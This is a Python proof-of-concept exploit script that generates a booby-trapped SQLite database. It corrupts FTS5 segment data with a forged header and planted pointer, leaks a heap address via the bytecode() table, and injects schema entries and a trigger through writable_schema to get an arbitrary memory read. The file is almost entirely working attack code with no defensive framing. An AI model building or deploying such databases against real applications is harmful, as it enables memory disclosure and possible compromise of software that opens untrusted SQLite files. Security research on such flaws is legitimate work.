#!/usr/bin/env python3
"""Robust runtime read PoC (dyn-read): LIMIT 1 + huge szLeaf.

Differences from agents/dyn-payload/gen_dyn.py:
  * forged Fts5Data header: nn = szLeaf = 0x7ffffff0 (no exact szLeaf needed)
  * trigger query: WHERE x.rowid <> D LIMIT 1  -> the VDBE stops right after the
    first row produced from the corrupted header (no second fts5SegIterNext).
  * K = byte offset from the leaked Fts5FullTable* (p = leak + K - 14).
    With --static ADDR: p = ADDR - 14 (no bytecode leak needed).

Usage: gen_read.py <src_join.db> <out.db> <K> [--static 0xADDR] [--limit 0]
"""
import os, subprocess, sys

SQLITE = "/tmp/dyn-read/sqlite3_354"
ARGS = [a for a in sys.argv[1:]]
STATIC = None
LIMIT = True
POS = []
i = 0
while i < len(ARGS):
    a = ARGS[i]
    if a == "--static":
        STATIC = int(ARGS[i + 1], 0); i += 2
    elif a == "--limit":
        LIMIT = ARGS[i + 1] not in ("0", "off", "no"); i += 2
    else:
        POS.append(a); i += 1
SRC, DB = POS[0], POS[1]
K = int(POS[2]) if len(POS) > 2 else 0

D = 0x7FFFFF01
SZLEAF = os.environ.get("SZHEX", "F0FFFF7FF0FFFF7F")  # 8 bytes: nn(4)+szLeaf(4)

def le64hex(x):
    return x.to_bytes(8, "little").hex().upper()

import sqlite3 as _sq
_c = _sq.connect(SRC)
LEAF_ID, _blk = _c.execute("SELECT id, block FROM ty_data WHERE length(block) > 100 ORDER BY id LIMIT 1").fetchone()
_HDR = bytes.fromhex("a0535300000000001600000016000000")
HDR_OFF = _blk.find(_HDR)
assert HDR_OFF > 0, "static header not found in ty leaf"
_c.close()


def run(db, sql):
    p = subprocess.run([SQLITE, db], input=sql, text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("sqlite3 failed: %s\n%s\n%s" % (p.returncode, p.stderr, p.stdout))
    return p


if os.path.exists(DB):
    os.remove(DB)
sql = """.dbconfig defensive off
ATTACH '%s' AS s;
CREATE TABLE p_tx_data(id INTEGER PRIMARY KEY, block BLOB);
INSERT INTO p_tx_data SELECT * FROM s.tx_data;
CREATE TABLE p_tx_idx(segid, term, pgno, PRIMARY KEY(segid, term)) WITHOUT ROWID;
INSERT INTO p_tx_idx SELECT * FROM s.tx_idx;
CREATE TABLE p_tx_docsize(id INTEGER PRIMARY KEY, sz BLOB);
INSERT INTO p_tx_docsize SELECT * FROM s.tx_docsize;
CREATE TABLE p_tx_config(k PRIMARY KEY, v) WITHOUT ROWID;
INSERT INTO p_tx_config SELECT * FROM s.tx_config;
CREATE TABLE p_data(id INTEGER PRIMARY KEY, block BLOB);
INSERT INTO p_data SELECT * FROM s.ty_data;
CREATE TABLE p_idx(segid, term, pgno, PRIMARY KEY(segid, term)) WITHOUT ROWID;
INSERT INTO p_idx SELECT * FROM s.ty_idx;
CREATE TABLE p_docsize(id INTEGER PRIMARY KEY, sz BLOB);
INSERT INTO p_docsize SELECT * FROM s.ty_docsize;
CREATE TABLE p_config(k PRIMARY KEY, v) WITHOUT ROWID;
INSERT INTO p_config SELECT * FROM s.ty_config;
DETACH s;
CREATE VIRTUAL TABLE ft USING fts5(a);
INSERT INTO ft(a) VALUES('hello world');
CREATE TABLE go(x);
INSERT INTO go VALUES(1);
CREATE VIEW lp AS SELECT 'decoy_lp' AS v WHERE 0;
CREATE VIEW pdyn AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW pwn AS SELECT 'decoy_pwn' AS z WHERE 0;
CREATE VIEW tx_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW tx_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0;
CREATE VIEW tx_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0;
CREATE VIEW tx_config AS SELECT 1 AS k, 2 AS v WHERE 0;
CREATE VIEW v_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW v_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0;
CREATE VIEW v_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0;
CREATE VIEW v_config AS SELECT 1 AS k, 2 AS v WHERE 0;
""" % SRC
run(DB, sql)

QMODE = os.environ.get("QMODE", "sub")
if not LIMIT:
    sel = "SELECT 'row:'||x.rowid FROM tx('a*') AS x CROSS JOIN v('a*') AS y WHERE x.rowid <> %d" % D
elif QMODE == "where":
    sel = ("SELECT 'row:'||x.rowid FROM tx('a*') AS x CROSS JOIN v('a*') AS y "
           "WHERE x.rowid <> %d LIMIT 1" % D)
elif QMODE == "offset":
    sel = ("SELECT 'row:'||x.rowid FROM tx('a*') AS x CROSS JOIN v('a*') AS y "
           "LIMIT 1 OFFSET 266")
else:  # sub
    sel = ("SELECT 'row:'||r FROM (SELECT x.rowid AS r FROM tx('a*') AS x CROSS JOIN v('a*') AS y) "
           "WHERE r <> %d LIMIT 1" % D)
trig = ("CREATE TRIGGER tr AFTER INSERT ON go BEGIN "
        "INSERT INTO pwn SELECT 'leak:'||v FROM lp; "
        "DELETE FROM tx_data; INSERT INTO tx_data SELECT * FROM p_tx_data; "
        "DELETE FROM tx_idx; INSERT INTO tx_idx SELECT * FROM p_tx_idx; "
        "DELETE FROM tx_docsize; INSERT INTO tx_docsize SELECT * FROM p_tx_docsize; "
        "DELETE FROM tx_config; INSERT INTO tx_config SELECT * FROM p_tx_config; "
        "DELETE FROM v_data; INSERT INTO v_data SELECT * FROM pdyn; "
        "DELETE FROM v_idx; INSERT INTO v_idx SELECT * FROM p_idx; "
        "DELETE FROM v_docsize; INSERT INTO v_docsize SELECT * FROM p_docsize; "
        "DELETE FROM v_config; INSERT INTO v_config SELECT * FROM p_config; "
        "INSERT INTO pwn " + sel + "; "
        "END")
esc = lambda s: s.replace("'", "''")
ios = "CREATE VIRTUAL TABLE %s USING fts5(c0, content='')"

if STATIC is not None:
    pdyn_sql = (
        "CREATE TABLE IF NOT EXISTS pdyn AS SELECT id, "
        "CASE WHEN id=@LEAF@ THEN unhex(hex(substr(block,1,@OFF@))||'@PTR@'||'@SZ@'||hex(substr(block,@OFF16@))) "
        "ELSE block END AS block FROM p_data")
    pdyn_sql = (pdyn_sql.replace('@LEAF@', str(LEAF_ID)).replace('@OFF16@', str(HDR_OFF + 17))
                .replace('@OFF@', str(HDR_OFF)).replace('@PTR@', le64hex(STATIC + K - 14)).replace('@SZ@', SZLEAF))
    lp_sql = "CREATE TABLE IF NOT EXISTS lp AS SELECT 'static' AS v"
else:
    pdyn_sql = (
        "CREATE TABLE IF NOT EXISTS pdyn AS WITH RECURSIVE "
        "leak(v) AS (SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'), "
        "hexs(s) AS (SELECT upper(substr(v,6)) FROM leak WHERE v LIKE 'vtab:%'), "
        "c(i,n) AS (SELECT 1,0 UNION ALL SELECT i+1, n*16 + instr('0123456789ABCDEF', substr(hexs.s,i,1)) - 1 FROM c, hexs WHERE i <= length(hexs.s)), "
        "ptr(b) AS (SELECT unhex(substr(x,15,2)||substr(x,13,2)||substr(x,11,2)||substr(x,9,2)||"
        "substr(x,7,2)||substr(x,5,2)||substr(x,3,2)||substr(x,1,2)) FROM (SELECT printf('%016X', n+@ADJ@) AS x FROM c ORDER BY i DESC LIMIT 1)) "
        "SELECT id, CASE WHEN id=@LEAF@ THEN unhex(hex(substr(block,1,@OFF@))||hex((SELECT b FROM ptr))||'@SZ@'||hex(substr(block,@OFF16@))) ELSE block END AS block FROM p_data")
    pdyn_sql = (pdyn_sql.replace('@ADJ@', str(K - 14)).replace('@LEAF@', str(LEAF_ID))
                .replace('@OFF16@', str(HDR_OFF + 17)).replace('@OFF@', str(HDR_OFF)).replace('@SZ@', SZLEAF))
    lp_sql = "CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'"

trap = [".dbconfig defensive off", "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','lp','lp',3,'%s');" % esc(lp_sql),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pdyn','pdyn',3,'%s');" % esc(pdyn_sql),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',3,'CREATE TABLE IF NOT EXISTS pwn(z)');",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','txcreate','tx',0,'%s');" % esc(ios % 'tx'),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vcreate','v',0,'%s');" % esc(ios % 'v'),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','go',0,'%s');" % esc(trig),
        "PRAGMA writable_schema=RESET;"]
run(DB, "\n".join(trap) + "\n")
print("built", DB, "K=%d" % K, "static=%s" % (hex(STATIC) if STATIC is not None else None))
